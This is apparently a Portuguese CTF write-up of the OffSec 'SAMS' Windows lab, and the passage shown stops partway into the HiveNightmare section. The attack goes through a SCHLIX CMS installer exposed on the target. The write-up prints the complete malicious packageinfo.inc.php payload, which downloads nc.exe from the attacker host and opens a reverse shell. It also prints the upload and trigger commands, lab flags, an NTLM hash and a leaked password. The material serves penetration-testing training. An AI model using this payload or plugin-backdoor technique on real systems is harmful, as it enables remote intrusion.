---
tags:
  - offsec
  - proving-grounds
  - windows
  - schlix
  - rce
  - hivenightmare
  - registry-hives
  - pass-the-hash
alvo: 192.168.147.248
hostname: SAMS-PC
servico:
  - Apache 2.4.48
  - PHP 7.3.29
  - SCHLIX CMS 2.2.6-6
  - SMB
  - MariaDB
cve:
  - CVE-2021-36934
exploit_db:
  - EDB-49838
nivel: Intermediário
status: Concluído
plataforma: OffSec Proving Grounds Practice
---

# SAMS — SCHLIX RCE, hives do Registro e Pass-the-Hash

> [!info] Artefatos reproduzíveis
> A pasta [Artefatos](./Artefatos/) contém somente materiais criados durante esta exploração: `packageinfo.inc.php`, `combo_mailchimp-1_0_1.zip`, `hive_dump.c`, `hive_dump.exe` e `hive.ps1`.

## Índice

- [[#1. Resultado e mapa mental]]
- [[#2. Pré-requisitos e convenções]]
- [[#3. Fase 1 — Descoberta de portas]]
- [[#4. Fase 2 — Enumeração web]]
- [[#5. Fase 3 — Identificação do SCHLIX e do exploit]]
- [[#6. Fase 4 — Preparação do banco controlado pelo atacante]]
- [[#7. Fase 5 — Instalação do SCHLIX]]
- [[#8. Fase 6 — Login administrativo]]
- [[#9. Fase 7 — Construção e upload do pacote malicioso]]
- [[#10. Fase 8 — Reverse shell e flag local]]
- [[#11. Fase 9 — Investigação do HiveNightmare]]
- [[#12. Fase 10 — Credencial exposta e primeiro SYSTEM]]
- [[#13. Fase 11 — Dump e análise dos hives]]
- [[#14. Fase 12 — Pass-the-Hash e prova final]]
- [[#15. Troubleshooting real]]
- [[#16. Causa-raiz e correções]]
- [[#17. Checklist reutilizável]]
- [[#18. Glossário]]
- [[#19. Cadeia final resumida]]
- [[#20. Fontes]]

---

## 1. Resultado e mapa mental

### Resultado comprovado

- Shell inicial: `sams-pc\sam`
- Flag local: `cd438e2db5eb6bdc3afda5c923e74628`
- Acesso máximo: `nt authority\system`
- Flag final: `d8fb545f94715fc707f81153e62d3d61`
- NTLM do Administrator: `0912e49206267ee2d62eb06cab756d48`
- Pass-the-Hash: comprovado com `impacket-psexec`, sem fornecer a senha.

### Como pensar antes de digitar comandos

```mermaid
flowchart TD
    A[Descobrir portas] --> B[HTTP revela XAMPP/Windows]
    B --> C[Enumerar diretórios]
    C --> D[/testing/install exposto]
    D --> E[Instalar SCHLIX usando MariaDB do atacante]
    E --> F[Criar admin controlado]
    F --> G[Upload autenticado de extensão]
    G --> H[packageinfo.inc.php executa PowerShell]
    H --> I[Reverse shell como sam]
    I --> J{Há shadow copy legível?}
    J -->|Não, neste estado do alvo| K[Inspecionar histórico e arquivos]
    K --> L[Senha SeriousSAM14 exposta]
    L --> M[Validar Administrator via SMB]
    M --> N[SYSTEM via PsExec]
    N --> O[Salvar SAM, SECURITY e SYSTEM]
    O --> P[Extrair NTLM com secretsdump]
    P --> Q[Pass-the-Hash]
    Q --> R[SYSTEM e proof.txt]
```

> [!important] Técnica pretendida, testada e vencedora
> **Pretendida:** CVE-2021-36934/HiveNightmare para ler hives através de Volume Shadow Copy como usuário comum.  
> **Testada:** PoC oficial, implementação própria em C e implementação PowerShell/C#; nenhuma shadow copy legível foi encontrada no estado atual desta instância.  
> **Vencedora:** credencial em backup do phpMyAdmin → Administrator → SYSTEM → dump real dos hives → extração do NTLM → Pass-the-Hash.  
> Não se deve chamar essas três coisas de “o mesmo método”.

### Analogia para iniciante

O SCHLIX funciona como um prédio cujo administrador pode instalar “módulos”. O bug permite entregar um módulo que parece legítimo, mas contém uma ordem escondida. Quando o painel lê a ficha “Sobre” do módulo, executa a ordem.

Os hives SAM, SECURITY e SYSTEM são como três partes de um cofre:

- `SAM`: contém contas locais e hashes;
- `SYSTEM`: contém o material usado para destravar os segredos da SAM;
- `SECURITY`: contém segredos LSA e credenciais armazenadas pelo sistema.

Um hash NTLM não é a senha em texto. Porém, em protocolos que aceitam autenticação NTLM, ele pode funcionar como um “crachá já validado”. Isso é Pass-the-Hash.

---

## 2. Pré-requisitos e convenções

### Endereços confirmados durante a sessão

| Papel | Valor | Origem |
|---|---:|---|
| Alvo | `192.168.147.248` | fornecido pelo laboratório e confirmado pelo Nmap |
| Atacante/VPN | `192.168.45.154` | saída real de `ip -br addr` |
| Hostname do alvo | `SAMS-PC` | `nxc smb` e `hostname` no shell |
| Reverse shell | TCP `4444` | porta escolhida para o listener |
| Servidor de `nc.exe` | TCP `8000` | porta escolhida para o HTTP local |

### Comando — confirmar a interface VPN do atacante

**Hipótese/Objetivo:** o payload precisa saber para qual IP retornar. A interface `tun0` normalmente pertence à VPN do laboratório, mas isso deve ser comprovado.

```bash
ip -br addr | rg '192\.168\.45\.'
```

#### Como o comando foi montado

| Parte | O que faz | Por que foi usada |
|---|---|---|
| `ip` | consulta interfaces e rotas Linux | identifica o endereço do atacante |
| `-br` | formato resumido, “brief” | reduz ruído |
| `addr` | mostra endereços das interfaces | procura o IPv4 da VPN |
| `\|` | envia a saída da esquerda para o programa da direita | filtra somente a rede esperada |
| `rg` | procura texto por expressão regular | localiza o IP rapidamente |
| `\.` | representa ponto literal na regex | evita que `.` signifique “qualquer caractere” |

#### Saída obtida

```text
tun0             UNKNOWN        192.168.45.154/24 fe80::517d:4a14:6c0c:9454/64
```

**O que observar:** o callback deve usar `192.168.45.154`, não o IP da Ethernet ou `127.0.0.1`.

**Decisão tomada:** usar `192.168.45.154` nos payloads e listeners.

### Ferramentas utilizadas

- Nmap 7.99
- curl
- ffuf 2.1.0-dev
- SearchSploit/Exploit-DB
- MariaDB local
- SCHLIX CMS 2.2.6-6
- NetExec (`nxc`)
- Impacket 0.14.0.dev0
- Netcat com `rlwrap`
- Git, ZIP e Python HTTP server

### Convenção dos blocos

- **Shell local — atacante:** comando executado no Kali/host de trabalho.
- **Shell remoto — alvo:** comando executado dentro do Windows comprometido.
- **Payload executado no alvo — não executar isoladamente no atacante:** código transportado para o servidor.

---

## 3. Fase 1 — Descoberta de portas

### 3.1 Varredura de todas as portas TCP

**Hipótese/Objetivo:** antes de procurar vulnerabilidades, precisamos saber quais superfícies realmente estão expostas. Um scan somente das 1.000 portas padrão poderia omitir serviços.

**Shell local — atacante:**

```bash
nmap -Pn -p- --min-rate 2000 -T4 192.168.147.248
```

#### Como o comando foi montado

| Parte | O que faz | Por que foi usada |
|---|---|---|
| `nmap` | scanner de rede | descobre portas TCP |
| `-Pn` | não depende de ping antes do scan | útil quando ICMP é bloqueado |
| `-p-` | testa portas `1–65535` | evita perder portas não padrão |
| `--min-rate 2000` | tenta enviar pelo menos 2.000 probes/s | acelera o laboratório |
| `-T4` | temporização agressiva, adequada a rede estável | reduz duração |
| `192.168.147.248` | endereço exato do alvo | mantém o escopo |

#### Saída obtida

```text
Nmap scan report for 192.168.147.248
Host is up (0.23s latency).
Not shown: 65530 filtered tcp ports (no-response)
PORT     STATE SERVICE
80/tcp   open  http
443/tcp  open  https
445/tcp  open  microsoft-ds
3306/tcp open  mysql
7680/tcp open  pando-pub
```

**O que observar:** HTTP/HTTPS justificam enumeração web; SMB indica Windows; MySQL pode sustentar o CMS; a combinação é coerente com XAMPP.

**Decisão tomada:** fazer detecção de versões somente nas cinco portas confirmadas, evitando novo scan amplo.

### 3.2 Detecção de versões e scripts padrão

**Shell local — atacante:**

```bash
nmap -Pn -sC -sV -O -p80,443,445,3306,7680 192.168.147.248
```

#### Como o comando foi montado

| Parte | O que faz | Motivo |
|---|---|---|
| `-sC` | scripts NSE padrão | coleta informações usuais |
| `-sV` | identifica versões | permite pesquisar vulnerabilidades |
| `-O` | tenta identificar o sistema operacional | confirma a família Windows |
| `-p80,443,445,3306,7680` | limita o scan às portas achadas | evita espera desnecessária |
| `,` | separa valores na lista | informa várias portas em uma opção |

#### Saída obtida

```text
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Apache httpd 2.4.48 ((Win64) OpenSSL/1.1.1k PHP/7.3.29)
443/tcp  open  ssl/http      Apache httpd 2.4.48 ((Win64) OpenSSL/1.1.1k PHP/7.3.29)
445/tcp  open  microsoft-ds?
3306/tcp open  mysql         MariaDB 10.3.24 or later (unauthorized)
7680/tcp open  pando-pub?

Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 10 (92%)
```

O certificado TLS tinha `commonName=localhost`, e o SMB usava assinatura habilitada, mas não obrigatória.

**O que observar:** `Win64`, PHP e MariaDB indicam uma aplicação PHP hospedada no Windows. O título Nmap era `Sam Elliot | Web Designer`.

**Decisão tomada:** analisar o site e enumerar diretórios.

### 3.3 Identificar hostname e versão SMB

**Objetivo da ferramenta:** o NetExec resume versão, domínio, hostname e política SMB sem autenticação válida.

```bash
nxc smb 192.168.147.248
```

#### Parâmetros

| Parte | Explicação |
|---|---|
| `nxc` | NetExec |
| `smb` | protocolo a consultar |
| `192.168.147.248` | alvo único e autorizado |

#### Saída obtida

```text
SMB  192.168.147.248 445 SAMS-PC [*] Windows 10 / Server 2019 Build 19041
(name:SAMS-PC) (domain:Sams-PC) (signing:False) (SMBv1:None)
```

**Decisão tomada:** registrar `SAMS-PC` como hostname e seguir pela web, pois SMB anônimo não forneceu shares.

---

## 4. Fase 2 — Enumeração web

### 4.1 Inspecionar HTTP e HTTPS diretamente

**Hipótese/Objetivo:** cabeçalhos e HTML podem revelar stack, comentários, caminhos e CMS.

```bash
curl -k -i --max-time 15 http://192.168.147.248/
```

#### Parâmetros

| Parte | Explicação |
|---|---|
| `curl` | cliente HTTP de linha de comando |
| `-k` | aceita certificado TLS inválido; é irrelevante no HTTP, mas foi mantido na dupla HTTP/HTTPS |
| `-i` | inclui cabeçalhos na saída |
| `--max-time 15` | interrompe após 15 segundos |
| `/` | raiz do site |

#### Saída obtida — trecho real

```text
HTTP/1.1 200 OK
Server: Apache/2.4.48 (Win64) OpenSSL/1.1.1k PHP/7.3.29
Content-Length: 17938
Content-Type: text/html

<title>Sam Elliot | Web Designer</title>
```

O corpo completo tinha 17.938 bytes; ele foi truncado aqui deliberadamente.

**O que observar:** a raiz é um portfólio estático e não exibe o CMS diretamente.

**Decisão tomada:** procurar diretórios ocultos.

### 4.2 Primeira tentativa com FFUF — caminho da wordlist incorreto

**Objetivo da ferramenta:** o FFUF substitui `FUZZ` por palavras de uma lista e compara as respostas.

```bash
ffuf -u http://192.168.147.248/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt \
  -e .php,.txt,.html -fc 404 -ac -t 50 -timeout 8
```

#### Parâmetros e operadores

| Parte | Explicação |
|---|---|
| `\` no fim da linha | continua o mesmo comando na linha seguinte |
| `-u .../FUZZ` | posição onde cada palavra será inserida |
| `-w` | caminho da wordlist |
| `-e` | testa também extensões |
| `.php,.txt,.html` | lista separada por vírgulas |
| `-fc 404` | filtra respostas HTTP 404 |
| `-ac` | tenta calibrar filtros automaticamente |
| `-t 50` | usa 50 workers |
| `-timeout 8` | limita cada requisição a 8 segundos |

#### Saída obtida

```text
stat /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt:
no such file or directory
```

**O que observar:** isso não diz nada sobre o alvo. É um erro local de caminho.

**Decisão tomada:** localizar uma wordlist existente antes de repetir.

### 4.3 Localizar a wordlist correta

```bash
rg --files /usr/share 2>/dev/null |
  rg '(directory-list-2\.3-medium|common\.txt|raft-medium-directories)' |
  head -20
```

#### Explicação

| Parte | Explicação |
|---|---|
| `rg --files /usr/share` | lista arquivos sob `/usr/share` |
| `2>/dev/null` | envia erros do descritor 2 para o dispositivo nulo |
| primeiro `\|` | passa a lista ao segundo `rg` |
| parênteses `(...)` | agrupam alternativas na regex |
| `\|` dentro da regex | significa “ou”; no comando real estava entre aspas |
| segundo pipe | passa os resultados ao `head` |
| `head -20` | mostra somente as primeiras 20 linhas |

#### Saída relevante

```text
/usr/share/seclists/Discovery/Web-Content/common.txt
/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

**Decisão tomada:** corrigir o caminho e filtrar também a resposta padrão.

### 4.4 Descobertas web

A raiz respondia com o mesmo documento de 17.938 bytes para vários nomes inválidos. Sem filtrar esse tamanho, o FFUF gerava falsos positivos. A execução útil terminou com:

```text
assets
licenses
phpmyadmin
server-status
server-info
testing
vendor
webalizer
```

O diretório decisivo foi `testing`.

### 4.5 Inspecionar `/testing/`

```bash
curl -i --max-time 15 http://192.168.147.248/testing/
```

#### Saída obtida

```text
HTTP/1.1 200 OK
X-Powered-By: PHP/7.3.29

There is no website configured at this address: http://192.168.147.248
```

**O que observar:** a resposta não é Apache 404; é PHP e corresponde ao mecanismo multisite do SCHLIX.

**Decisão tomada:** testar os caminhos convencionais do CMS, especialmente `/testing/install/`.

> [!note] Conhecimento implícito declarado
> `install`, `admin`, `system` e `web` são nomes comuns na estrutura do SCHLIX. Um iniciante não precisa adivinhar: eles também podem ser obtidos com uma enumeração recursiva dentro de `/testing/`.

### 4.6 Confirmar o instalador

```bash
curl -i --max-time 5 http://192.168.147.248/testing/install/
```

#### Saída obtida — trecho

```text
HTTP/1.1 200 OK
Set-Cookie: gusrinstall=6059m68ioioqu2k0og7dre8nfn; path=/

<title>SCHLIX CMS Installation | 1. Welcome</title>
```

**O que observar:** o instalador está funcional. Isso explica a mensagem de multisite: a aplicação ainda não foi finalizada.

**Decisão tomada:** identificar a versão/vulnerabilidade e fornecer ao instalador um banco controlado pelo atacante.

---

## 5. Fase 3 — Identificação do SCHLIX e do exploit

### 5.1 Pesquisar no SearchSploit

**Objetivo da ferramenta:** pesquisar a cópia local do Exploit-DB pelo nome e versão do software.

```bash
searchsploit SCHLIX 2.2.6
```

#### Parâmetros

| Parte | Explicação |
|---|---|
| `searchsploit` | pesquisa exploits locais |
| `SCHLIX` | produto |
| `2.2.6` | versão observada no instalador/pacote |

#### Saída obtida

```text
Schlix CMS 2.2.6-6 - 'title' Persistent Cross-Site Scripting | 49837.txt
Schlix CMS 2.2.6-6 - Arbitary File Upload (Authenticated)     | 49897.txt
Schlix CMS 2.2.6-6 - Remote Code Execution (Authenticated)   | 49838.txt
```

**O que observar:** o RCE exige autenticação. O instalador exposto resolve essa restrição porque permite definir uma nova conta administrativa.

**Decisão tomada:** ler o exploit completo.

### 5.2 Ler EDB-49838

```bash
searchsploit -x multiple/webapps/49838.txt
```

#### Parâmetros

| Parte | Explicação |
|---|---|
| `-x` | exibe o conteúdo do exploit |
| `multiple/webapps/49838.txt` | caminho retornado pela pesquisa |

#### Informação obtida

O exploit descreve:

1. login administrativo;
2. acesso a `/admin/app/core.blockmanager`;
3. instalação de um ZIP baseado no Mailchimp;
4. PHP acrescentado em `blocks/mailchimp/packageinfo.inc.php`;
5. execução ao abrir a tela “About”.

Fonte original: https://www.exploit-db.com/exploits/49838

**Decisão tomada:** preparar o banco local e concluir o instalador.

---

## 6. Fase 4 — Preparação do banco controlado pelo atacante

### 6.1 Iniciar MariaDB e criar banco/usuário

**Hipótese/Objetivo:** o PHP do alvo precisa alcançar um MySQL. O banco ficará no IP VPN do atacante e aceitará somente o IP do alvo.

> [!warning] ⚠️ Comando sensível
> A senha aparece em texto puro no histórico do shell e a instrução concede privilégios sobre um banco.

```bash
sudo systemctl start mariadb
```

| Parte | Explicação |
|---|---|
| `sudo` | executa com privilégio administrativo local |
| `systemctl` | gerencia serviços |
| `start mariadb` | inicia o banco |

```bash
sudo mysql -e "CREATE DATABASE IF NOT EXISTS schlixdb;
CREATE USER IF NOT EXISTS 'schlix'@'192.168.147.248' IDENTIFIED BY 'LabSams2026!';
GRANT ALL PRIVILEGES ON schlixdb.* TO 'schlix'@'192.168.147.248';
FLUSH PRIVILEGES;"
```

#### Como o comando foi montado

| Parte | Explicação |
|---|---|
| `mysql` | cliente MariaDB/MySQL |
| `-e` | executa a string SQL fornecida |
| aspas duplas | mantêm todas as instruções como um argumento do shell |
| `IF NOT EXISTS` | evita erro se banco/usuário já existir |
| `'schlix'@'192.168.147.248'` | permite o usuário somente a partir do alvo |
| `schlixdb.*` | todas as tabelas do banco `schlixdb` |
| `;` | encerra cada instrução SQL |
| `FLUSH PRIVILEGES` | recarrega privilégios |

#### Verificação real

```text
User    Host
schlix  192.168.147.248
Database (schlixdb)
schlixdb
```

**Decisão tomada:** tornar o serviço acessível pela VPN.

### 6.2 Corrigir o bind local

O primeiro teste mostrou:

```text
LISTEN 0 80 127.0.0.1:3306 0.0.0.0:*
bind_address 127.0.0.1
```

`127.0.0.1` aceita somente conexões da própria máquina.

> [!warning] ⚠️ Alteração sensível de configuração
> Expor MariaDB em todas as interfaces deve ser temporário e protegido por firewall/ACL.

```text
/etc/mysql/mariadb.conf.d/50-server.cnf

- bind-address = 127.0.0.1
+ bind-address = 0.0.0.0
```

Depois:

```bash
sudo systemctl restart mariadb
```

| Parte | Explicação |
|---|---|
| `restart` | encerra e inicia novamente para aplicar a configuração |
| `mariadb` | serviço alterado |

#### Verificação

```bash
ss -ltnp | rg ':3306'
```

| Parte | Explicação |
|---|---|
| `ss` | lista sockets |
| `-l` | somente listening |
| `-t` | TCP |
| `-n` | não resolve nomes |
| `-p` | mostra processo |
| `rg ':3306'` | filtra a porta |

```text
LISTEN 0 80 0.0.0.0:3306 0.0.0.0:* users:(("mariadbd",pid=442840,fd=28))
```

**Decisão tomada:** prosseguir para o instalador.

---

## 7. Fase 5 — Instalação do SCHLIX

### 7.1 Caminho visual no navegador

🖥️ **Na interface (jeito simples):**

1. Abra `http://192.168.147.248/testing/install/`.
2. Aceite os termos.
3. Na tela de banco, use:
   - Host: `192.168.45.154`
   - Porta: `3306`
   - Banco: `schlixdb`
   - Usuário: `schlix`
   - Senha: `LabSams2026!`
4. Configure:
   - Site: `SAMS Lab`
   - ID: `main`
   - Admin: `admin`
   - Senha: `LabAdmin2026!`
   - Marque “Disable multi-site and use wildcard URL”.
5. Escolha instalação sem sample data.
6. Aguarde a tela final.

> [!warning] ⚠️ Credenciais didáticas
> As senhas acima foram criadas para esta instância de laboratório e não devem ser reutilizadas.

### 7.2 Método headless usado

🤖 **Como eu fiz (headless/script):**

Primeiro, uma cookie jar preservou a sessão do instalador:

```bash
curl -sS --max-time 5 \
  -c /tmp/sams_cookies \
  -b /tmp/sams_cookies \
  http://192.168.147.248/testing/install/
```

| Parte | Explicação |
|---|---|
| `-sS` | oculta progresso, mas mantém erros |
| `-c` | grava cookies recebidos |
| `-b` | envia cookies já gravados |
| `/tmp/sams_cookies` | arquivo temporário da sessão |

O teste AJAX do banco foi:

```bash
curl -sS --max-time 8 \
  -c /tmp/sams_cookies \
  -b /tmp/sams_cookies \
  -d 'db_host=192.168.45.154&db_database=schlixdb&db_username=schlix&db_password=LabSams2026%21&db_port=3306&db_socket=' \
  'http://192.168.147.248/testing/install/index.php?action=testdatabase'
```

#### Partes novas

| Parte | Explicação |
|---|---|
| `-d` | envia corpo POST `application/x-www-form-urlencoded` |
| `&` dentro das aspas | separa campos do formulário; não cria processos em background porque está entre aspas |
| `%21` | URL encoding de `!` |
| `?action=testdatabase` | parâmetro GET que seleciona a ação AJAX do instalador |

#### Saída obtida

```json
{"status":200,"data":"OK"}
```

A configuração foi enviada para `action=database`. Essa requisição levou mais de 10 segundos porque o alvo executou muitas queries sequenciais através da VPN e o primeiro `curl` terminou por timeout. O banco, porém, mostrou que as tabelas e o usuário `admin` tinham sido criados.

O passo final foi:

```bash
curl -sS --max-time 10 \
  -c /tmp/sams_cookies \
  -b /tmp/sams_cookies \
  -d 'installsample=0&submit=Submit' \
  'http://192.168.147.248/testing/install/index.php?action=finish'
```

#### Campos

| Campo | Significado |
|---|---|
| `installsample=0` | perfil sem dados demonstrativos |
| `submit=Submit` | satisfaz a verificação de submissão |

#### Saída obtida — trecho

```text
Database sample installation is done
You may now login to:
http://192.168.147.248/testing/admin/

Admin username: admin
Admin password: LabAdmin2026!
```

**O que observar:** a instalação gerou 68 tabelas e um hash bcrypt para `admin`. A lentidão não era falha de credencial; era custo de round-trips SQL.

**Decisão tomada:** autenticar pelo endpoint AJAX.

---

## 8. Fase 6 — Login administrativo

### 8.1 Obter token CSRF

```bash
curl -sS --max-time 15 \
  -c /tmp/sams_admin_cookies \
  -b /tmp/sams_admin_cookies \
  http://192.168.147.248/testing/admin/
```

#### HTML obtido

```html
<form id="admin-login-form"
      data-action="/testing/admin/userlogin/"
      method="post"
      enctype="multipart/form-data">
  <input type="hidden" name="_csrftoken"
         value="0f767dc5753bea09afc9d1e537e77d0b41b823a0" />
</form>
```

**O que observar:** `_csrftoken` deve ser enviado junto com a mesma sessão.

**Decisão tomada:** reproduzir o envio AJAX que o JavaScript faria.

### 8.2 Fazer login

```bash
curl -sS --max-time 15 \
  -c /tmp/sams_admin_cookies \
  -b /tmp/sams_admin_cookies \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'X-Schlix-Ajax: 1' \
  -F '_csrftoken=0f767dc5753bea09afc9d1e537e77d0b41b823a0' \
  -F 'username=admin' \
  -F 'password=LabAdmin2026!' \
  -F 'remember=0' \
  'http://192.168.147.248/testing/admin/userlogin/'
```

#### Parâmetros novos

| Parte | Explicação |
|---|---|
| `-H` | adiciona cabeçalho HTTP |
| `X-Requested-With` | marca a requisição como AJAX |
| `X-Schlix-Ajax: 1` | faz o SCHLIX devolver JSON em vez de uma página |
| `-F` | cria um formulário multipart, igual ao navegador |
| `_csrftoken` | vincula a ação à sessão |
| `remember=0` | não cria login persistente |

#### Saída obtida

```json
{"status":200,"data":{"messages":["Login successful"],
"url_redirect":"\/testing\/admin\/app\/core.blockmanager",
"hide_form":true}}
```

**Decisão tomada:** remover o diretório de instalação, pois o painel bloqueava todas as outras ações enquanto ele existisse.

### 8.3 Remover o instalador

> [!warning] ⚠️ Ação destrutiva no alvo
> O comando remove o diretório `/testing/install` da instância do laboratório.

```bash
curl -sS --max-time 15 \
  -c /tmp/sams_admin_cookies \
  -b /tmp/sams_admin_cookies \
  -d 'deleteinstalldir=1' \
  'http://192.168.147.248/testing/admin/action/deleteinstalldir'
```

#### Saída obtida

```text
Installation directory has been removed completely
Installation directory no longer exists or has been renamed or deleted.
You're good to go!
```

**Decisão tomada:** construir e enviar o pacote RCE.

---

## 9. Fase 7 — Construção e upload do pacote malicioso

### 9.1 Baixar a extensão legítima

**Objetivo da ferramenta:** o Git obtém a estrutura esperada pelo instalador do SCHLIX.

```bash
git clone --depth 1 \
  https://github.com/calip/app_mailchimp.git \
  /tmp/app_mailchimp
```

| Parte | Explicação |
|---|---|
| `git clone` | clona um repositório |
| `--depth 1` | baixa somente o commit mais recente |
| URL | projeto usado pelo EDB-49838 |
| `/tmp/app_mailchimp` | destino local explícito |

#### Saída obtida

```text
Cloning into '/tmp/app_mailchimp'...
```

**Decisão tomada:** acrescentar o callback ao `packageinfo.inc.php` do bloco.

### 9.2 Conteúdo completo do payload

> [!danger] Payload executado no alvo — não executar isoladamente no atacante
> O código baixa `nc.exe` e cria uma conexão reversa.

```php
<?php

$name = 'mailchimp';
$type = 'block';
$guid = '860e9d79-c5d0-37e4-894e-cdc19d06c7c3';
$version = '1.0';
$license = 'MIT';
$description = 'Mailchimp is the leading email marketing platform, that lets you send out fully customized email and newsletter campaigns to your subscribers. It is an imperative tool to build and follow through on your sales funnel, and helps you create and maintain lasting relations with your site visitors and customers.';
$author = 'Alip';
$url = 'https://github.com/calip/app_mailchimp';
$email = 'asalip.putra@gmail.com';
$copyright = 'Copyright &copy;2019 calip';
$command = shell_exec('powershell.exe -NoProfile -WindowStyle Hidden -Command "Invoke-WebRequest http://192.168.45.154:8000/nc.exe -OutFile C:\Windows\Temp\nc.exe; C:\Windows\Temp\nc.exe -e cmd.exe 192.168.45.154 4444"');
echo "<pre>$command</pre>";
```

#### Como o payload funciona

| Trecho | Explicação |
|---|---|
| `shell_exec(...)` | pede ao PHP para iniciar um comando do Windows |
| `powershell.exe` | interpretador usado para download |
| `-NoProfile` | não carrega perfil do usuário |
| `-WindowStyle Hidden` | evita janela visível |
| `-Command` | executa a string seguinte |
| `Invoke-WebRequest` | baixa um arquivo |
| `-OutFile` | define o destino |
| `;` dentro do PowerShell | executa o próximo comando após o download |
| `nc.exe -e cmd.exe` | liga a entrada/saída do Netcat ao `cmd.exe` |
| `192.168.45.154 4444` | IP e porta do listener confirmados anteriormente |

### 9.3 Compactar o pacote

```bash
zip -q -r /tmp/combo_mailchimp-1_0_1.zip mailchimp
```

| Parte | Explicação |
|---|---|
| `zip` | cria arquivo ZIP |
| `-q` | modo silencioso |
| `-r` | inclui diretórios recursivamente |
| destino | nome esperado no fluxo do exploit |
| `mailchimp` | raiz estrutural do pacote |

#### Verificação real

```bash
unzip -l /tmp/combo_mailchimp-1_0_1.zip | head -15
```

| Parte | Explicação |
|---|---|
| `unzip -l` | lista sem extrair |
| pipe | envia a listagem ao `head` |
| `head -15` | limita a 15 linhas |

```text
mailchimp/
mailchimp/blocks/
mailchimp/blocks/mailchimp/
mailchimp/blocks/mailchimp/packageinfo.inc.php
mailchimp/apps/
mailchimp/apps/mailchimp/
```

**Decisão tomada:** iniciar os serviços de transporte antes de acionar o payload.

### 9.4 Servidor HTTP e listener

**Shell local — atacante, terminal 1:**

```bash
python3 -m http.server 8000
```

| Parte | Explicação |
|---|---|
| `python3 -m` | executa um módulo como programa |
| `http.server` | servidor HTTP simples |
| `8000` | porta escolhida |

**Shell local — atacante, terminal 2:**

```bash
rlwrap nc -lvnp 4444
```

| Parte | Explicação |
|---|---|
| `rlwrap` | adiciona histórico e edição de linha |
| `nc` | Netcat |
| `-l` | escuta |
| `-v` | modo verboso |
| `-n` | não resolve DNS |
| `-p 4444` | porta local |

```text
listening on [any] 4444 ...
```

### 9.5 Upload pelo painel

🖥️ **Na interface (jeito simples):**

1. Entre em `/testing/admin/app/core.blockmanager`.
2. Clique em **New Category** e crie `payload`.
3. Clique em **Install a package**.
4. Selecione `combo_mailchimp-1_0_1.zip`.
5. Digite `LabAdmin2026!`.
6. Clique em **Go**.

🤖 **Como eu fiz (headless/script):**

```bash
curl -sS --max-time 20 \
  -c /tmp/sams_admin_cookies \
  -b /tmp/sams_admin_cookies \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'X-Schlix-Ajax: 1' \
  -F '_csrftoken=0f767dc5753bea09afc9d1e537e77d0b41b823a0' \
  -F 'zipfileupload=@/tmp/combo_mailchimp-1_0_1.zip;type=application/x-zip-compressed' \
  -F 'MAX_FILE_SIZE=2097152' \
  -F 'zipfileupload__total_file_size=0' \
  -F 'zipfileupload__max_file_count=20' \
  -F 'password=LabAdmin2026!' \
  'http://192.168.147.248/testing/admin/app/core.blockmanager?ajax=1&action=install'
```

#### Partes específicas

| Parte | Explicação |
|---|---|
| `@/tmp/...zip` | o `@` manda o curl ler o conteúdo do arquivo |
| `;type=...` | informa o MIME type |
| `MAX_FILE_SIZE` | limite que o formulário espera |
| `?ajax=1&action=install` | solicita resposta AJAX e seleciona a ação de instalação |
| `&` | separa os dois parâmetros GET; a URL está entre aspas |

#### Saída obtida

```json
{"status":200,"data":"OK"}
```

**Decisão tomada:** abrir o item `mailchimp`, que recebeu ID `21`.

### 9.6 Acionar o RCE

```bash
curl -sS --max-time 15 \
  -c /tmp/sams_admin_cookies \
  -b /tmp/sams_admin_cookies \
  'http://192.168.147.248/testing/admin/app/core.blockmanager?action=edititem&id=21'
```

#### Explicação da URL

| Parte | Explicação |
|---|---|
| `core.blockmanager` | aplicação administrativa |
| `action=edititem` | abre um item |
| `id=21` | ID real do bloco instalado |

#### Saída do curl

```text
curl: (28) Operation timed out after 15002 milliseconds with 0 bytes received
```

**O que observar:** aqui o timeout era esperado: `shell_exec` aguardava o `nc.exe`, enquanto a conexão reversa já estava ativa.

No servidor HTTP:

```text
192.168.147.248 - - [27/Jul/2026 22:43:02] "GET /nc.exe HTTP/1.1" 200 -
```

No listener:

```text
connect to [192.168.45.154] from (UNKNOWN) [192.168.147.248] 50411
Microsoft Windows [Version 10.0.19045.2728]

C:\xampp\htdocs\testing>
```

**Decisão tomada:** confirmar identidade e capturar a flag local.

### 9.7 Burp Suite

**Não executado nesta máquina — alternativa didática**

1. Configure Firefox para usar o proxy `127.0.0.1:8080`.
2. Abra o painel e intercepte o login/upload.
3. Em **Proxy → HTTP history**, envie a requisição para **Repeater**.
4. No Inspector, confira:
   - cookie de sessão;
   - `_csrftoken`;
   - `zipfileupload`;
   - `password`;
   - query `ajax=1&action=install`.
5. Altere uma variável por vez.
6. Indicador de sucesso: JSON `status:200`.
7. Se vier HTML de login, a sessão expirou. Se vier aviso do instalador, remova `/install`. Se vier CSRF inválido, capture um token novo na mesma sessão.

---

## 10. Fase 8 — Reverse shell e flag local

### 10.1 Confirmar contexto

**Shell remoto — alvo:**

```cmd
whoami
```

| Parte | Explicação |
|---|---|
| `whoami` | mostra a identidade do processo atual |

```text
sams-pc\sam
```

```cmd
hostname
```

```text
Sams-PC
```

**O que observar:** o RCE não entregou Administrator; entregou o usuário local `sam`.

### 10.2 Listar antes de ler a flag

```cmd
dir C:\Users\sam\Desktop
```

| Parte | Explicação |
|---|---|
| `dir` | lista arquivos |
| caminho absoluto | evita depender do diretório atual |

```text
07/27/2026  06:19 PM                34 local.txt
```

```cmd
type C:\Users\sam\Desktop\local.txt
```

| Parte | Explicação |
|---|---|
| `type` | imprime arquivo de texto no `cmd.exe` |

```text
cd438e2db5eb6bdc3afda5c923e74628
```

**Decisão tomada:** investigar a técnica de escalada indicada pelo laboratório: HiveNightmare.

---

## 11. Fase 9 — Investigação do HiveNightmare

### 11.1 Conceito do CVE-2021-36934

O HiveNightmare/SeriousSAM depende de duas condições:

1. ACLs permissivas permitirem que um usuário comum leia cópias dos hives;
2. existir ao menos uma Volume Shadow Copy contendo SAM, SYSTEM e SECURITY.

